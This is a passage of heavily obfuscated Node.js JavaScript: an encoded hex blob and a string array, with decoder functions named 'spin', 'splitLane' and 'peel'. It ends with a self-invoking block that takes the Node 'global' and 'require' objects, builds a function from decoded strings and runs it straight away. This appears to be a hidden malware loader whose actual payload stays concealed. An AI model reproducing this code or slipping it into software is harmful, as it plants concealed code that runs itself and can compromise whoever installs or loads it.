f40425a42141c77141c58185b425a44145d0940584618461a58435b4e5c1c581840450f0f46461c1c4209555c47420f694c450955560f50550f181c1c460f425e451a1c406f1f1d50551d46505a465c4700054d1c42460f525c0f07531669511c1a555c464455445369531a1d5a5352445a055c185d57580f0f1d09770f5901091f4618141a1d0f41091f47491f1d5d40181f56590f501f41591d1909475d5d455b580940094609450d1f1a1a575c451f6f0252511440045a4644461c1442460c5258465a1850505340146902551a0f590f46405c1a5345140655495142515d57695356405d08005b0f770f58184e4e5d021f586f556f0f1f1c475d16585d1646185a445d0d47185246525c41431d5b4309514f1c560943515a06401a53411a5d095f5d5555551f1d4d52404455075a491d090d161d5744751f410f414044691609585f034244401405460f5c4e43161d401c1d0d1d1c1a584158094703520f140f4745041d5a164d1f0447490942551f4714595c1c04451a695c420f0a1404020975195b4e5140461c4005464046475d475b0451181a0f4e6f1c520801510340181c46555b55425a460f405c5c520f42185e09460f141d460a050c4e5c5b1e5b4f08555f59475a1d555f40511a425b0d1f51550457585d5b0f56411409697715535e0f4d071f581d51091a495046095d025b5d770c465a5a040f0209554616491a46515d0969674047465a5a1a0f064609400f6f400f5d4209444677465a1c1d55465140414e1f145c585f6f1f4c095114190c5e4f1c515e4d0d1c1c1d1d14','52465b59775c5546775b5051','587a604355','00060c0107065b724c5e4c7e','050d0006070c00775f78475370','0701445e50516472','7f52657777','05050001000d04024472507c4671','5d65585144','7e7852787e','0607000407050c6c656c665e71','4e5e7b7173','515c5d7178','5961506455','4363647a7c','567f445656','58515a53405c','5d6d60717b','4744585d40','4741564740465d5a53','050201050c0200435a6477607e','766352655d','06060d070303015e777c597855','5178616665'];TghwdOdQG_MnA=function(){return y_HBbNPu;};return TghwdOdQG_MnA();}function spin(N$GoHynjf,csvUT$TOwLcIGbr){var GIwGeyq$pBRh$tPWWdcsMU=hAJAesq_JLSEuFACQC,LNKYAYNKfMtvX$Z={'eLURQ':function(lYNE__v,SZCcTOWeAH_COeRxTGn$WgF){return lYNE__v<SZCcTOWeAH_COeRxTGn$WgF;},'mUdPa':function(S_dpjtr,EINLKkdNc_bPjh$XGf){return S_dpjtr*EINLKkdNc_bPjh$XGf;},'ehiEL':function(zPUtwQBxjWy$s,JpfcnleFXYijPJdDOHexf$Z){return zPUtwQBxjWy$s+JpfcnleFXYijPJdDOHexf$Z;},'KfQCC':function(R$cqu$mPbSLBkMGjJDV,MXOWZMTTiNbb){return R$cqu$mPbSLBkMGjJDV%MXOWZMTTiNbb;},'iYTEO':function(RTg$_sNKH,BiYq$w$f){return RTg$_sNKH+BiYq$w$f;},'zjOEG':function(bHnRFIApMVPBiGN,dAcr_VALuEHxEZcR$r){return bHnRFIApMVPBiGN%dAcr_VALuEHxEZcR$r;}};for(var ZErqcFyimpxXrgaYdAEdv,gUNCYafOIgX,HBmpAHK_s$zfgi,ioifSeLYiXDwLK,sefbPKRdhWvyxTvPot,kXZU$kSwkIbNLltTdmPnHA,bsMelZnQVGMlxOW_Bid=[],TjejmurSKaJMc=parseFloat(-0x85)*0x23+-0x2*parseInt(-parseInt(0x692))+0x50b,THwkUqfhZjNSzxeSAsWMwp=csvUT$TOwLcIGbr[parseInt(0xf01)*0x1+0x12*parseFloat(-parseInt(0x69))+parseInt(0x1)*parseInt(-0x79f)];TjejmurSKaJMc<N$GoHynjf[GIwGeyq$pBRh$tPWWdcsMU(0x102)];)bsMelZnQVGMlxOW_Bid[TjejmurSKaJMc]=N$GoHynjf[GIwGeyq$pBRh$tPWWdcsMU(0xec)](TjejmurSKaJMc),TjejmurSKaJMc+=parseInt(0x1ce)+-0x178+0x1*-parseInt(0x55);for(ZErqcFyimpxXrgaYdAEdv=bsMelZnQVGMlxOW_Bid[GIwGeyq$pBRh$tPWWdcsMU(0x102)],TjejmurSKaJMc=0xf76+parseInt(0xc)*parseInt(0x31f)+parseInt(-0x34ea);LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0x109)](TjejmurSKaJMc,ZErqcFyimpxXrgaYdAEdv);)gUNCYafOIgX=LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xff)](THwkUqfhZjNSzxeSAsWMwp,LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xfe)](TjejmurSKaJMc,csvUT$TOwLcIGbr[Math.ceil(0x965)+Math.trunc(parseInt(0x1))*parseInt(-parseInt(0xfd4))+Number(-parseInt(0x670))*-0x1]))+LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xf8)](THwkUqfhZjNSzxeSAsWMwp,csvUT$TOwLcIGbr[parseInt(0xa88)+-parseInt(0x1c8a)+Math.trunc(parseInt(0x1204))]),sefbPKRdhWvyxTvPot=(HBmpAHK_s$zfgi=LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0x103)](THwkUqfhZjNSzxeSAsWMwp*(TjejmurSKaJMc+csvUT$TOwLcIGbr[Math.trunc(-0x107d)+-parseInt(0x1845)+parseInt(-0xd97)*-parseInt(0x3)]),LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xfd)](THwkUqfhZjNSzxeSAsWMwp,csvUT$TOwLcIGbr[-0x22e9+-0xe*parseFloat(-0x95)+parseFloat(parseInt(0x1ac7))])))%ZErqcFyimpxXrgaYdAEdv,kXZU$kSwkIbNLltTdmPnHA=bsMelZnQVGMlxOW_Bid[ioifSeLYiXDwLK=gUNCYafOIgX%ZErqcFyimpxXrgaYdAEdv],bsMelZnQVGMlxOW_Bid[ioifSeLYiXDwLK]=bsMelZnQVGMlxOW_Bid[sefbPKRdhWvyxTvPot],bsMelZnQVGMlxOW_Bid[sefbPKRdhWvyxTvPot]=kXZU$kSwkIbNLltTdmPnHA,THwkUqfhZjNSzxeSAsWMwp=LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xf8)](LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0x103)](gUNCYafOIgX,HBmpAHK_s$zfgi),csvUT$TOwLcIGbr[0x23a5+0x3*parseFloat(-parseInt(0xb5e))+parseFloat(-parseInt(0x186))]),TjejmurSKaJMc+=Math.max(0x25f,parseInt(0x25f))*0xd+parseFloat(-parseInt(0x1))*Math.ceil(-parseInt(0x18ee))+-0x10*parseInt(0x37c);return bsMelZnQVGMlxOW_Bid[GIwGeyq$pBRh$tPWWdcsMU(0x10a)]('');}function splitLane(eLUszraJkpmX$JsD$QuozXp){var SKVdKeM$AbRjWjqaSkGOp=hAJAesq_JLSEuFACQC,dagkhdddUjoRSu={'bKpbb':function(PkAGjpnHszT$mEZnQzf,o_fHhukYsIVEcUX_RkmRqnNbC,XCEwoqg$Lv$khFTBnAGlh){return PkAGjpnHszT$mEZnQzf(o_fHhukYsIVEcUX_RkmRqnNbC,XCEwoqg$Lv$khFTBnAGlh);}},SglEL$Sv=String[SKVdKeM$AbRjWjqaSkGOp(0xf3)](0x41+-0x665+parseInt(0x8)*0xc8),OgcqTcXhJI_IMRVlPqxb=dagkhdddUjoRSu[SKVdKeM$AbRjWjqaSkGOp(0x101)](spin,eLUszraJkpmX$JsD$QuozXp,NX);return(OgcqTcXhJI_IMRVlPqxb=(OgcqTcXhJI_IMRVlPqxb=(OgcqTcXhJI_IMRVlPqxb=OgcqTcXhJI_IMRVlPqxb[SKVdKeM$AbRjWjqaSkGOp(0x104)]('^')[SKVdKeM$AbRjWjqaSkGOp(0x10a)](SglEL$Sv))[SKVdKeM$AbRjWjqaSkGOp(0x104)]('*1')[SKVdKeM$AbRjWjqaSkGOp(0x10a)]('^'))[SKVdKeM$AbRjWjqaSkGOp(0x104)]('*0')[SKVdKeM$AbRjWjqaSkGOp(0x10a)]('*'))[SKVdKeM$AbRjWjqaSkGOp(0x104)](SglEL$Sv);}function peel(qX_gDrR){var FL$GHld$mZu=hAJAesq_JLSEuFACQC,ibnSRxTjQcTAifowL_d={'lNTwa':function(j_MR$WI,D_wnzHLScT$cjAhuXfxKbnI,F$wviCFUswiJ){return j_MR$WI(D_wnzHLScT$cjAhuXfxKbnI,F$wviCFUswiJ);}};return ibnSRxTjQcTAifowL_d[FL$GHld$mZu(0xf4)](spin,qX_gDrR,SX);}!function(zuJdVXGkXx_Lm$KBKvBCbyqw,xjgMLOy_XP$fwd){var Xp_mfwVYitP=hAJAesq_JLSEuFACQC,LviozqWUdhwBLxpTKHqcDZD={'JLfLJ':function(JBnRAG_UMVtZrG$DbpQjyWZOGIE,kGxQjykFeaAxwkgYN_RzYLVdL){return JBnRAG_UMVtZrG$DbpQjyWZOGIE(kGxQjykFeaAxwkgYN_RzYLVdL);},'BWfQi':function(vUfc$OsuZRtnkrFXArU,adQhjNidtD_$dz){return vUfc$OsuZRtnkrFXArU===adQhjNidtD_$dz;},'wWPNH':Xp_mfwVYitP(0xed),'iQlep':function(ObxXLfa__ujiXa,cHL$KMIcutXeVBz,uqOt_NAFcZjLdxq$RdbRhnSDRu){return ObxXLfa__ujiXa(cHL$KMIcutXeVBz,uqOt_NAFcZjLdxq$RdbRhnSDRu);},'woLGp':Xp_mfwVYitP(0xf2)};zuJdVXGkXx_Lm$KBKvBCbyqw['z']=z;var uNyslBeHWxyFSwDM=LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](splitLane,Xp_mfwVYitP(0xf0));zuJdVXGkXx_Lm$KBKvBCbyqw[uNyslBeHWxyFSwDM[parseFloat(parseInt(0x1))*parseFloat(parseInt(0xfd3))+0x245d+-parseInt(0xa70)*0x5]]=xjgMLOy_XP$fwd,LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0x107)](typeof module,uNyslBeHWxyFSwDM[-parseInt(0x1980)+parseFloat(-0x2257)*Math.trunc(-parseInt(0x1))+parseInt(0xae)*Math.trunc(-parseInt(0xd))])&&(zuJdVXGkXx_Lm$KBKvBCbyqw[uNyslBeHWxyFSwDM[Math.max(-parseInt(0x11),-parseInt(0x11))*parseInt(0x24b)+Math.ceil(0x1)*0x1502+-0x1*Number(-parseInt(0x11fb))]]=module);var whI$HYhYohOcpJxH=peel(LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0x100)]),LNhqd_kfvBQHZWyBtz$hdAT=peel[whI$HYhYohOcpJxH[Xp_mfwVYitP(0x105)](-parseInt(0xbb8)+Number(0xe9f)+-0x2e7,-parseInt(0x1)*parseInt(parseInt(0x20f6))+-parseInt(0x19cd)+0x1d67*parseInt(0x2))],SnmhDZgoGxyn_CHjI$uCuf=LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfa)](LNhqd_kfvBQHZWyBtz$hdAT,'',LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](peel,LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xee)]));LNhqd_kfvBQHZWyBtz$hdAT('',LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](SnmhDZgoGxyn_CHjI$uCuf,peel(Xp_mfwVYitP(0xf1))))(Math.max(-0x242f,-parseInt(0x242f))+parseInt(0x404)*parseInt(-parseInt(0x5))+parseInt(0x842)*parseInt(0x8));}(global,require);
